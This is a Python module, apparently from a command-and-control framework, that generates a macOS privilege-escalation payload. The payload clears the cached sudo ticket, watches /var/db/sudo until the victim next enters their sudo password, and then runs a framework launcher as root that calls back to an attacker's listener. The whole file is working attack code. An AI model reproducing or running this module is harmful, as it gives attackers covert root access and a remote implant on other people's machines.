from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        # extract all of our options
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]

        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            user_agent=user_agent,
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")

        launcher = launcher.replace("'", "\\'")
        launcher = launcher.replace("echo", "")
        parts = launcher.split("|")
        launcher = f"sudo python -c {parts[0]}"
        return ModuleResult(
            data=f"""
import os
import time
import subprocess
sudoDir = "/var/db/sudo"
subprocess.call(['sudo -K'], shell=True)
oldTime = time.ctime(os.path.getmtime(sudoDir))
exitLoop=False
while exitLoop is False:
    newTime = time.ctime(os.path.getmtime(sudoDir))
    if oldTime != newTime:
        try:
            subprocess.call(['{launcher}'], shell=True)
            exitLoop = True
        except:
            pass
            """
        )
